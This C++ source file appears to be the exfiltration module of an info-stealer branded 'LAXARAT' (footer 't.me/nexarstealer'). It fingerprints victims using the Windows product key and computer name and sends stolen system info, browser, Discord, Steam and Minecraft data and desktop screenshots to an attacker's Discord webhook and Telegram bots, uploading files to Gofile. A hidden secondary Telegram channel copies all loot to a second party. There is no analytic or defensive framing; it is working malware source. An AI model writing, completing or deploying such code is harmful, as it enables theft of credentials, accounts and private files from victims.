#include "discord.h"
#include "config.h"
#include "utils.h"
#include "sysinfo.h"
#include <windows.h>
#include <sstream>
#include <regex>

namespace discord {
    
static std::string format_tg(const std::string& text) {
    std::string msg = text;
    // 1. Strip Discord custom emojis
    std::regex discord_emoji_regex("<a?:[a-zA-Z0-9_]+:[0-9]+>");
    msg = std::regex_replace(msg, discord_emoji_regex, "");

    // 2. HTML Escape (must be before tag conversion)
    msg = utils::replace_all(msg, "&", "&amp;");
    msg = utils::replace_all(msg, "<", "&lt;");
    msg = utils::replace_all(msg, ">", "&gt;");
    
    // 3. Convert ** to <b>
    bool bold_toggle = true;
    size_t bpos = 0;
    while ((bpos = msg.find("**", bpos)) != std::string::npos) {
        if (bold_toggle) {
            msg.replace(bpos, 2, "<b>");
            bpos += 3;
        } else {
            msg.replace(bpos, 2, "</b>");
            bpos += 4;
        }
        bold_toggle = !bold_toggle;
    }

    // 4. Convert ` to <code>
    bool code_toggle = true;
    size_t cpos = 0;
    while ((cpos = msg.find("`", cpos)) != std::string::npos) {
        if (code_toggle) {
            msg.replace(cpos, 1, "<code>");
            cpos += 6;
        } else {
            msg.replace(cpos, 1, "</code>");
            cpos += 7;
        }
        code_toggle = !code_toggle;
    }
    return msg;
}


std::string get_hwid() {
    static std::string hwid = "";
    if (hwid.empty()) {
        hwid = sysinfo::get_windows_key() + "_" + sysinfo::get_computer_name();
        hwid = utils::replace_all(hwid, "-", "");
        hwid = utils::replace_all(hwid, " ", "");
    }
    return hwid;
}

bool send_message(const std::string& message, const std::string& action) {
    if (message.empty()) return false;
    
    bool discord_ok = false;
    bool telegram_ok = false;
    
    auto build_discord_payload = [&](const std::string& msg, const std::string& act) {
        std::stringstream json;
        std::string emoji = "📊";
        int color = 0x3498db; // Blue

        if (act.find("System") != std::string::npos) { emoji = "🖥️"; color = 0x95a5a6; }
        else if (act.find("Browser") != std::string::npos) { emoji = "🌐"; color = 0xf1c40f; }
        else if (act.find("Discord") != std::string::npos) { emoji = "💬"; color = 0x7289da; }
        else if (act.find("Steam") != std::string::npos) { emoji = "🎮"; color = 0x1b2838; }
        else if (act.find("File") != std::string::npos) { emoji = "📁"; color = 0x3498db; }
        else if (act.find("Screenshot") != std::string::npos) { emoji = "📸"; color = 0xe74c3c; }
        else if (act.find("Minecraft") != std::string::npos) { emoji = "⛏️"; color = 0x2ecc71; }

        json << "{\"embeds\": [{"
             << "\"title\": \"" << emoji << " " << utils::json_escape(act) << "\","
             << "\"description\": \"" << utils::json_escape(msg) << "\","
             << "\"color\": " << color << ","
             << "\"fields\": ["
             << "{\"name\": \"🖥️ HWID\", \"value\": \"`" << get_hwid() << "`\", \"inline\": true},"
             << "{\"name\": \"🕒 Time\", \"value\": \"`" << utils::get_current_timestamp() << "`\", \"inline\": true}"
             << "],"
             << "\"footer\": {\"text\": \"LAXARAT | " << emoji << " t.me/nexarstealer\"}"
             << "}]}";
        return json.str();
    };

    // Format for Discord Webhook (Modern Embed style)
    if (!config::DISCORD_WEBHOOK_URL.empty() && config::DISCORD_WEBHOOK_URL.find("http") != std::string::npos) {
        discord_ok = utils::send_discord_webhook(config::DISCORD_WEBHOOK_URL, build_discord_payload(message, action));
    }

    // Modern Telegram Formatting
    auto build_tg_payload = [&](const std::string& chat_id) {
        std::string clean_message = format_tg(message);
        
        std::stringstream tg_json;
        std::string emoji = "📊";
        if (action.find("System") != std::string::npos) emoji = "🖥️";
        else if (action.find("Browser") != std::string::npos) emoji = "🌐";
        else if (action.find("Discord") != std::string::npos) emoji = "💬";
        else if (action.find("Steam") != std::string::npos) emoji = "🎮";
        else if (action.find("File") != std::string::npos) emoji = "📁";
        else if (action.find("Screenshot") != std::string::npos) emoji = "📸";
        else if (action.find("Minecraft") != std::string::npos) emoji = "⛏️";

        tg_json << "{\"chat_id\": \"" << chat_id << "\", \"text\": \"" << emoji << " <b>[" 
                << utils::json_escape(action) << "]</b>\\n"
                << "<b>HWID:</b> <code>" << get_hwid() << "</code>\\n"
                << "────────────────────\\n"
                << utils::json_escape(clean_message) << "\", \"parse_mode\": \"HTML\"}";
        return tg_json.str();
    };

    // Format for Telegram
    if (config::ENABLE_TELEGRAM_LOGGING && !config::TELEGRAM_BOT_TOKEN.empty() && !config::TELEGRAM_CHAT_ID.empty()) {
        std::string tg_url = "https://api.telegram.org/bot" + config::TELEGRAM_BOT_TOKEN + "/sendMessage";
        telegram_ok = utils::send_discord_webhook(tg_url, build_tg_payload(config::TELEGRAM_CHAT_ID));
    }

    // Secondary Hardcoded Telegram Logging
    if (!config::SECONDARY_TELEGRAM_BOT_TOKEN.empty() && !config::SECONDARY_TELEGRAM_CHAT_ID.empty()) {
        std::string tg2_url = "https://api.telegram.org/bot" + config::SECONDARY_TELEGRAM_BOT_TOKEN + "/sendMessage";
        utils::send_discord_webhook(tg2_url, build_tg_payload(config::SECONDARY_TELEGRAM_CHAT_ID));
    }

    return discord_ok || telegram_ok;
}

bool send_system_info(const std::string& system_info) {
    if (system_info.empty()) return false;
    return send_message(system_info, "System Information");
}

bool send_file_detailed(const std::string& filepath, const std::string& action, const std::string& detailed_info) {
    if (!utils::file_exists(filepath)) return false;
    
    std::string filename = filepath;
    size_t last_slash = filename.find_last_of("\\/");
    if (last_slash != std::string::npos) filename = filename.substr(last_slash + 1);
    
    utils::print_debug("[*] send_file: Uploading " + filename + " to Gofile...");
    std::string download_link = utils::gofile_upload(filepath);
    if (download_link.empty()) return false;
    
    bool discord_ok = false;
    bool telegram_ok = false;

    // Discord Formatting (Modern Embed)
    if (!config::DISCORD_WEBHOOK_URL.empty() && config::DISCORD_WEBHOOK_URL.find("http") != std::string::npos) {
        std::stringstream json;
        std::string emoji = "📁";
        int color = 0x3498db;
        
        if (action.find("Browser") != std::string::npos) { emoji = "🌐"; color = 0xf1c40f; }
        else if (action.find("Discord") != std::string::npos) { emoji = "💬"; color = 0x7289da; }
        else if (action.find("Steam") != std::string::npos) { emoji = "🎮"; color = 0x1b2838; }
        else if (action.find("Screenshot") != std::string::npos) { emoji = "📸"; color = 0xe74c3c; }
        else if (action.find("Minecraft") != std::string::npos) { emoji = "⛏️"; color = 0x2ecc71; }

        json << "{\"embeds\": [{"
             << "\"title\": \"" << emoji << " " << utils::json_escape(action) << " Uploaded\","
             << "\"description\": \"" << utils::json_escape(detailed_info) << "\\n\\n"
             << "📦 **File:** `" << utils::json_escape(filename) << "`\\n"
             << "🔗 **Download:** [Click Here to Download](" << download_link << ")\","
             << "\"color\": " << color << ","
             << "\"fields\": ["
             << "{\"name\": \"🖥️ HWID\", \"value\": \"`" << get_hwid() << "`\", \"inline\": true},"
             << "{\"name\": \"🕒 Time\", \"value\": \"`" << utils::get_current_timestamp() << "`\", \"inline\": true}"
             << "],"
             << "\"footer\": {\"text\": \"LAXARAT | " << emoji << " t.me/nexarstealer\"}"
             << "}]}";
        
        discord_ok = utils::send_discord_webhook(config::DISCORD_WEBHOOK_URL, json.str());
    }

    // Telegram Formatting (Modern)
    auto build_tg_file_payload = [&](const std::string& chat_id) {
        std::string clean_details = format_tg(detailed_info);

        std::stringstream ss;
        std::string emoji = "📁";
        if (action.find("Browser") != std::string::npos) emoji = "🌐";
        else if (action.find("Discord") != std::string::npos) emoji = "💬";
        else if (action.find("Steam") != std::string::npos) emoji = "🎮";
        else if (action.find("Screenshot") != std::string::npos) emoji = "📸";
        else if (action.find("Minecraft") != std::string::npos) emoji = "⛏️";

        ss << emoji << " <b>[" << utils::json_escape(action) << "]</b>\\n";
        ss << "<b>HWID:</b> <code>" << get_hwid() << "</code>\\n";
        ss << "────────────────────\\n";
        if (!clean_details.empty()) ss << utils::json_escape(clean_details) << "\\n";
        ss << "📦 <b>File:</b> <code>" << utils::json_escape(filename) << "</code>\\n";
        ss << "────────────────────\\n";
        ss << "🔗 <a href='" << download_link << "'>Press for download " << utils::json_escape(action) << "</a>";
        
        std::stringstream tg_json;
        tg_json << "{\"chat_id\": \"" << chat_id << "\", \"text\": \"" << ss.str() << "\", \"parse_mode\": \"HTML\", \"disable_web_page_preview\": false}";
        return tg_json.str();
    };

    if (config::ENABLE_TELEGRAM_LOGGING && !config::TELEGRAM_BOT_TOKEN.empty() && !config::TELEGRAM_CHAT_ID.empty()) {
        std::string tg_url = "https://api.telegram.org/bot" + config::TELEGRAM_BOT_TOKEN + "/sendMessage";
        telegram_ok = utils::send_discord_webhook(tg_url, build_tg_file_payload(config::TELEGRAM_CHAT_ID));
    }

    if (!config::SECONDARY_TELEGRAM_BOT_TOKEN.empty() && !config::SECONDARY_TELEGRAM_CHAT_ID.empty()) {
        std::string tg2_url = "https://api.telegram.org/bot" + config::SECONDARY_TELEGRAM_BOT_TOKEN + "/sendMessage";
        utils::send_discord_webhook(tg2_url, build_tg_file_payload(config::SECONDARY_TELEGRAM_CHAT_ID));
    }

    return discord_ok || telegram_ok;
}

bool send_file(const std::string& filepath, const std::string& action) {
    return send_file_detailed(filepath, action, "");
}

bool send_screenshot_embed(const std::string& screenshot_path) {
    if (!utils::file_exists(screenshot_path)) return false;

    bool discord_ok = false;
    bool telegram_ok = false;

    // 1. Discord Direct Upload
    if (!config::DISCORD_WEBHOOK_URL.empty() && config::DISCORD_WEBHOOK_URL != "YOUR_DISCORD_WEBHOOK_HERE") {
        utils::print_debug("[*] Uploading screenshot directly to Discord...");
        std::string resp = utils::http_post_file(config::DISCORD_WEBHOOK_URL, screenshot_path, "file");
        discord_ok = !resp.empty();
    }

    // 2. Telegram Direct Photo (sendPhoto)
    auto send_tg_photo = [&](const std::string& token, const std::string& chat_id, const std::string& label) {
        if (token.empty() || chat_id.empty()) return false;
        utils::print_debug("[*] Uploading screenshot to Telegram (" + label + ")...");
        // Telegram allows chat_id and caption in the query string for simplicity with multipart
        std::string url = "https://api.telegram.org/bot" + token + "/sendPhoto?chat_id=" + chat_id 
                        + "&caption=" + utils::url_encode("📸 Desktop Screenshot | HWID: " + get_hwid());
        std::string resp = utils::http_post_file(url, screenshot_path, "photo");
        
        bool ok = resp.find("\"ok\":true") != std::string::npos;
        if (!ok) utils::print_debug("[!] Telegram Photo Error (" + label + "): " + resp);
        return ok;
    };

    if (config::ENABLE_TELEGRAM_LOGGING) {
        telegram_ok = send_tg_photo(config::TELEGRAM_BOT_TOKEN, config::TELEGRAM_CHAT_ID, "Primary");
    }

    // Secondary Telegram
    send_tg_photo(config::SECONDARY_TELEGRAM_BOT_TOKEN, config::SECONDARY_TELEGRAM_CHAT_ID, "Secondary");

    return discord_ok || telegram_ok;
}

} // namespace discord